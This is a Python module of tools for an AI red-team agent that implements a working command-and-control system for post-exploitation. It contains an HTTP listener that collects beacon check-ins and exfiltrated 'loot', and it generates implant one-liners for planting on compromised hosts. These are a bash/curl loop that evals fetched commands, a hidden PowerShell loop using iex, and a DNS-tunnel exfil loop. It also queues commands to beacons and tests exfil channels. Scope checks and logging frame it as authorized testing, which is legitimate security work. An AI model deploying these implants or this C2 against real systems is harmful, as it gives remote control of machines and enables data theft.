"""Command-and-control (C2) + comms/exfil tooling for authorized post-exploitation.

Everything here runs on the *approved host* (this Kali container) and reuses the
same guardrails as the rest of the agent:

  * The C2 listener is hosted locally on the approved host. Beacon check-ins and
    uploaded loot are captured to the engagement session dir, so the whole C2
    channel is part of the audit trail like every other command.
  * Any REMOTE endpoint the agent reaches out to — a beacon's call-in IP it wants
    to task, or an exfil target it pushes a canary to — is validated against the
    engagement scope BEFORE anything is sent. Out-of-scope hosts are refused.

This is for proving a compromise path (foothold -> callback -> controlled comms ->
demonstrated exfil route) on infrastructure you are authorized to test. It is not
for stealth against third parties; keep the logging on.
"""
from __future__ import annotations

import http.server
import shlex
import threading
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import parse_qs, urlparse

from strands import tool

from ..config import get_config
from ..scope import ScopeError
from ..session import get_session
from .runner import _get_scope, run_raw


def _now() -> str:
    return datetime.now(timezone.utc).isoformat()


def _resolve_port(port: int) -> int:
    """Map the special value -1 to the configured default C2 port
    (REDTEAM_C2_PORT). 0 keeps its meaning of 'auto-pick a free port'."""
    return get_config().c2_port if port == -1 else port


# --------------------------------------------------------------------------
# Listener state
# --------------------------------------------------------------------------
@dataclass
class Beacon:
    beacon_id: str
    source_ip: str
    first_seen: str
    last_seen: str
    checkins: int = 0


@dataclass
class ListenerState:
    port: int
    bind: str
    server: "http.server.ThreadingHTTPServer"
    thread: threading.Thread
    started: str
    loot_dir: Path
    beacons: dict[str, Beacon] = field(default_factory=dict)
    tasks: dict[str, list[str]] = field(default_factory=dict)
    results: list[dict] = field(default_factory=list)


# Module-global registry of running listeners, keyed by port.
_LISTENERS: dict[int, ListenerState] = {}
_LOCK = threading.Lock()


def _loot_root() -> Path:
    d = get_session().dir / "c2"
    d.mkdir(parents=True, exist_ok=True)
    return d


def _make_handler(state: ListenerState):
    class Handler(http.server.BaseHTTPRequestHandler):
        # Silence the default stderr access log; we keep our own audit log.
        def log_message(self, *_args) -> None:  # noqa: N802
            pass

        def _reply(self, code: int, body: bytes = b"") -> None:
            self.send_response(code)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            if body:
                self.wfile.write(body)

        def _beacon_id(self, qs: dict) -> str:
            vals = qs.get("id") or qs.get("b")
            return (vals[0] if vals else self.client_address[0]).strip()[:120]

        def do_GET(self) -> None:  # noqa: N802
            qs = parse_qs(urlparse(self.path).query)
            bid = self._beacon_id(qs)
            ip = self.client_address[0]
            with _LOCK:
                b = state.beacons.get(bid)
                if b is None:
                    b = Beacon(bid, ip, _now(), _now())
                    state.beacons[bid] = b
                b.source_ip = ip
                b.last_seen = _now()
                b.checkins += 1
                task = ""
                if state.tasks.get(bid):
                    task = state.tasks[bid].pop(0)
            get_session().log_command(
                "c2",
                f"[beacon GET] port={state.port} id={bid} ip={ip} task={task!r}",
                0, 0.0, f"checkin #{b.checkins}",
            )
            self._reply(200, task.encode())

        def do_POST(self) -> None:  # noqa: N802
            qs = parse_qs(urlparse(self.path).query)
            bid = self._beacon_id(qs)
            length = int(self.headers.get("Content-Length", 0) or 0)
            body = self.rfile.read(length) if length else b""
            ts = datetime.now(timezone.utc).strftime("%Y%m%d-%H%M%S-%f")
            safe = "".join(c if c.isalnum() or c in "-_." else "-" for c in bid)
            loot_path = state.loot_dir / f"{safe}-{ts}.bin"
            loot_path.write_bytes(body)
            with _LOCK:
                state.results.append({
                    "ts": _now(), "beacon_id": bid,
                    "ip": self.client_address[0],
                    "bytes": len(body), "path": str(loot_path),
                })
            get_session().log_command(
                "c2",
                f"[beacon POST] port={state.port} id={bid} "
                f"ip={self.client_address[0]} bytes={len(body)}",
                0, 0.0, f"saved -> {loot_path}",
            )
            self._reply(200, b"ok")

    return Handler


# --------------------------------------------------------------------------
# Tools
# --------------------------------------------------------------------------
@tool
def c2_start_listener(port: int = -1, bind: str = "0.0.0.0") -> str:
    """Host a C2 / exfil listener locally on the approved host (this container).

    Starts a lightweight HTTP listener in a background thread that:
      * answers beacon check-ins (GET /b?id=<name>) and hands back any command
        queued for that beacon (see `c2_task_beacon`), and
      * captures beacon results and exfiltrated data (POST /r?id=<name>),
        writing each upload to the engagement's `c2/` loot directory.

    Every check-in and upload is logged to the session command log, so the whole
    channel stays in the audit trail. Pair with `c2_generate_beacon` to produce
    the callback one-liner to run on an in-scope compromised host.

    Port choice matters for reachability, not stealth: prefer a port you have
    PUBLISHED in docker-compose (so in-scope targets can reach the container) and
    that the target's egress is likely to allow OUTBOUND (443/8443/80). Do not
    rely on a random free port for real callbacks — on bridge networking only
    published ports are reachable.

    Args:
        port: TCP port to listen on. -1 (default) uses the configured default
            (REDTEAM_C2_PORT, 8443). 0 auto-picks a free port — LOOPBACK/host-net
            tests only, since an unpublished port is unreachable by real targets.
        bind: Local interface to bind. Default "0.0.0.0" so in-scope targets can
            reach the approved host; use "127.0.0.1" for host-only tests.
    """
    port = _resolve_port(port)
    with _LOCK:
        if port and port in _LISTENERS:
            s = _LISTENERS[port]
            return f"[already running] C2 listener on {s.bind}:{port} since {s.started}"
    try:
        server = http.server.ThreadingHTTPServer((bind, port), lambda *a: None)
        actual_port = server.server_address[1]  # resolves 0 -> the chosen port
        loot_dir = _loot_root() / f"listener-{actual_port}"
        loot_dir.mkdir(parents=True, exist_ok=True)
        state = ListenerState(
            port=actual_port, bind=bind, server=server,
            thread=threading.Thread(),  # replaced below
            started=_now(), loot_dir=loot_dir,
        )
        server.RequestHandlerClass = _make_handler(state)
        t = threading.Thread(target=server.serve_forever, daemon=True)
        state.thread = t
        t.start()
        with _LOCK:
            _LISTENERS[actual_port] = state
        port = actual_port
    except OSError as e:
        return f"[ERROR] Could not bind {bind}:{port} — {e}"
    reach = "" if port == get_config().c2_port else (
        f"\n  NOTE: port {port} must be published in docker-compose (or use "
        f"host networking) for real targets to reach it.")
    get_session().log_command(
        "c2", f"[listener start] {bind}:{port}", 0, 0.0, "listening")
    return (
        f"C2 listener up on {bind}:{port} (approved host).\n"
        f"  beacon check-in : GET  http://<approved-host>:{port}/b?id=<name>\n"
        f"  result / exfil  : POST http://<approved-host>:{port}/r?id=<name>\n"
        f"  loot dir        : {loot_dir}{reach}\n"
        f"Next: c2_generate_beacon(callback_host=..., port={port}) to get the "
        f"callback one-liner, then c2_beacons()/c2_task_beacon() to drive it."
    )


@tool
def c2_generate_beacon(
    callback_host: str,
    port: int = -1,
    os: str = "linux",
    interval: int = 10,
    beacon_id: str = "",
    transport: str = "http",
) -> str:
    """Generate a callback (beacon) one-liner to plant on an in-scope host.

    Produces a small polling implant that check-ins to the local C2 listener,
    runs any queued command, and posts the output back. Plant it via your
    foothold (a webshell, an RCE, an authenticated session) ON A HOST THAT IS
    IN SCOPE — this proves the callback + comms + exfil path end to end.

    The callback host is where YOUR listener lives (the approved host). Provide
    the address the target can reach it on.

    Args:
        callback_host: Address of the approved host the beacon calls back to
            (e.g. the container's LAN IP the target can route to). For the "dns"
            transport this is the domain/nameserver your DNS collector answers for.
        port: Listener port from `c2_start_listener`. -1 (default) uses the
            configured default (REDTEAM_C2_PORT, 8443). Ignored for "dns".
        os: "linux" (bash/curl) or "windows" (powershell). Default "linux".
            The "dns" transport emits a bash one-liner only.
        interval: Seconds between check-ins (default 10).
        beacon_id: Optional label for the beacon; defaults to the target hostname.
        transport: "http" (full duplex: tasking + exfil via the HTTP listener) or
            "dns" (exfil-only beacon-out that tunnels output through DNS label
            queries — useful when only 53/udp egress is allowed. Requires a DNS
            collector on the C2 side; see the returned note).
    """
    port = _resolve_port(port)
    url = f"http://{callback_host}:{port}"
    idlabel = beacon_id or "$(hostname -s)"

    if transport.lower() == "dns":
        payload = (
            f"while :; do "
            f"d=$(id 2>&1 | od -An -tx1 | tr -d ' \\n'); "
            f"i=0; for c in $(echo $d | fold -w48); do "
            f"dig +short +time=3 +tries=1 "
            f"$i.$c.{idlabel}.{callback_host} A >/dev/null; "
            f"i=$((i+1)); done; "
            f"sleep {interval}; done"
        )
        note = "Bash DNS exfil beacon (POCs DNS-only egress)."
    elif os.lower() == "windows":
        idexpr_ps = f"'{beacon_id}'" if beacon_id else "([System.Environment]::MachineName)"
        payload = (
            f"powershell -nop -w hidden -c \"while($true){{"
            f"try{{$c=(Invoke-WebRequest -UseBasicParsing "
            f"'{url}/b?id='+{idexpr_ps}).Content;"
            f"if($c){{$o=(iex $c 2>&1|Out-String);"
            f"Invoke-WebRequest -UseBasicParsing -Method POST "
            f"-Body $o '{url}/r?id='+{idexpr_ps}|Out-Null}}}}catch{{}};"
            f"Start-Sleep {interval}}}\""
        )
        note = "PowerShell polling beacon."
    else:
        idexpr_sh = f"'{beacon_id}'" if beacon_id else "$(hostname -s)"
        payload = (
            f"while :; do c=$(curl -s '{url}/b?id={idexpr_sh}'); "
            f"[ -n \"$c\" ] && eval \"$c\" 2>&1 | "
            f"curl -s -X POST --data-binary @- '{url}/r?id={idexpr_sh}' "
            f">/dev/null; sleep {interval}; done"
        )
        note = "Bash/curl polling beacon (backgrounds cleanly with: nohup bash -c '<payload>' &)."

    get_session().log_command(
        "c2", f"[beacon gen] os={os} transport={transport} callback={url}",
        0, 0.0, note)
    return (
        f"# {note}\n"
        f"# Plant ONLY on an in-scope, compromised host. Calls back to {url}.\n\n"
        f"{payload}\n"
    )


@tool
def c2_beacons() -> str:
    """List active C2 listeners, checked-in beacons, and captured loot/exfil.

    Use this to see which compromised hosts have called back, their source IPs
    and check-in counts, any queued tasks, and every file uploaded (beacon
    output or exfiltrated data) with its on-disk path in the engagement dir.
    """
    with _LOCK:
        if not _LISTENERS:
            return "No C2 listeners running. Start one with c2_start_listener()."
        lines: list[str] = []
        for port, s in sorted(_LISTENERS.items()):
            lines.append(f"== listener {s.bind}:{port} (since {s.started}) ==")
            if not s.beacons:
                lines.append("  (no beacons have checked in yet)")
            for bid, b in s.beacons.items():
                queued = len(s.tasks.get(bid, []))
                lines.append(
                    f"  beacon {bid!r} ip={b.source_ip} checkins={b.checkins} "
                    f"last={b.last_seen} queued_tasks={queued}")
            if s.results:
                lines.append(f"  loot ({len(s.results)} uploads):")
                for r in s.results[-10:]:
                    lines.append(
                        f"    {r['ts']} id={r['beacon_id']} ip={r['ip']} "
                        f"{r['bytes']}B -> {r['path']}")
        return "\n".join(lines)


@tool
def c2_task_beacon(beacon_id: str, command: str, port: int = 8443) -> str:
    """Queue a command for a checked-in beacon to run on its next check-in.

    This is the interactive-comms half of the C2 channel: the compromised host
    polls the listener, receives this command, executes it, and posts the output
    back (captured as loot, visible via `c2_beacons`).

    Scope guard: the beacon must have checked in from an IP that is IN SCOPE, or
    the task is refused — the agent will not drive a callback from a host outside
    the engagement authorization.

    Args:
        beacon_id: The beacon label/id as shown by `c2_beacons`.
        command: Shell/PowerShell command for the beacon to execute.
        port: Listener the beacon belongs to (default 8443).
    """
    with _LOCK:
        s = _LISTENERS.get(port)
        if s is None:
            return f"[ERROR] No listener on port {port}. Start one first."
        b = s.beacons.get(beacon_id)
        if b is None:
            return (f"[ERROR] No beacon {beacon_id!r} has checked in on port "
                    f"{port}. See c2_beacons().")
    try:
        _get_scope().assert_in_scope(b.source_ip)
    except ScopeError as e:
        return f"[SCOPE BLOCKED] {e}"
    with _LOCK:
        s.tasks.setdefault(beacon_id, []).append(command)
        depth = len(s.tasks[beacon_id])
    get_session().log_command(
        "c2", f"[task queue] id={beacon_id} ip={b.source_ip}: {command}",
        0, 0.0, f"queued (depth {depth})")
    return (f"Queued for beacon {beacon_id!r} (ip {b.source_ip}). It will run on "
            f"the next check-in; output shows up in c2_beacons().")


@tool
def c2_stop_listener(port: int = 8443) -> str:
    """Stop a running C2 listener and free its port. Loot on disk is kept.

    Args:
        port: Port of the listener to stop (default 8443).
    """
    with _LOCK:
        s = _LISTENERS.pop(port, None)
    if s is None:
        return f"No listener running on port {port}."
    try:
        s.server.shutdown()
        s.server.server_close()
    except Exception as e:  # noqa: BLE001
        return f"[warn] listener on {port} removed but shutdown raised: {e}"
    get_session().log_command("c2", f"[listener stop] port={port}", 0, 0.0, "stopped")
    return f"Stopped C2 listener on port {port}. Loot retained at {s.loot_dir}."


@tool
def c2_exfil_test(
    target: str,
    method: str = "http",
    port: int = 8443,
    marker: str = "REDTEAM-EXFIL-CANARY",
) -> str:
    """Actively test an outbound comms / exfil channel to an in-scope endpoint.

    Sends a small, benign canary from the approved host toward `target` over the
    chosen channel to demonstrate that data can move between the testing machine
    and the target's environment. Scope-enforced: `target` must be in scope.

    Methods:
      * "http" — HTTP POST the canary to target:port/r  (pairs with a listener
        you host on the target side, or the target's own service).
      * "dns"  — emit a DNS lookup of <marker>.<target> (classic DNS-tunnel probe).
      * "icmp" — send ICMP echo carrying the marker as payload.

    Use this to prove an egress/exfil path, then record it as a finding.

    Args:
        target: In-scope host/IP the canary is sent to.
        method: "http", "dns", or "icmp" (default "http").
        port: Port for the http method (default 8443).
        marker: Canary string to send (default "REDTEAM-EXFIL-CANARY").
    """
    try:
        _get_scope().assert_in_scope(target)
    except ScopeError as e:
        return f"[SCOPE BLOCKED] {e}"
    stamp = f"{marker}-{datetime.now(timezone.utc).strftime('%H%M%S')}"
    m = method.lower()
    if m == "http":
        cmd = (f"curl -s -m 15 -X POST --data-binary "
               f"{shlex.quote(stamp)} http://{shlex.quote(target)}:{port}/r"
               f"?id=exfil-test -w '\\n[http %{{http_code}}]\\n'")
    elif m == "dns":
        cmd = f"dig +short +time=5 {shlex.quote(stamp + '.' + target)} A"
    elif m == "icmp":
        cmd = (f"ping -c 3 -p "
               f"$(printf %s {shlex.quote(stamp)} | xxd -p | head -c32) "
               f"{shlex.quote(target)}")
    else:
        return f"[ERROR] Unknown method {method!r}. Use http, dns, or icmp."
    return run_raw(cmd, tool_name="c2-exfil", timeout=30)